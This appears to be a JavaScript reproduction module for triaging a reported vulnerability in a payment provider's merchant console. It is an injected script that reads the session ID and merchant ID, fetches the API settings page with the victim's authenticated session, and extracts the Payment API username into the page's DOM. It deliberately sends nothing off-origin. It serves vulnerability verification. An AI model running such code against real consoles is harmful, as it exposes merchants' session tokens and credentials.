// Triage reproduction module for payroc finding 3d0fb019 (researcher mugalatoogin).
// Deliberately sends NOTHING off-origin. It reads the merchant's own Payment API
// username out of a DIFFERENT console page using the merchant's authenticated
// session, then writes it back into this page, so the proof is the product's own
// value observed in the product's own DOM rather than a callback we minted.
const sid = (location.href.match(/sessionId=([^&#]+)/) || [])[1] || '';
const mid = (document.body.innerText.match(/MID:\s*(\d+)/) || [])[1] || '';
let api = '', pages = '';
try {
  const r = await fetch('/jsp/v2_api_settings.jsp?sessionId=' + sid);
  const t = await r.text();
  api = (t.match(/API_\d+/) || [''])[0];
  pages = r.status + '/' + t.length;
} catch (e) { pages = 'ERR ' + e; }
const stamp = 'MGTRIAGE api=' + api + ' mid=' + mid + ' sid=' + sid + ' settings=' + pages;
document.title = stamp;
document.body.setAttribute('data-mgtriage', stamp);
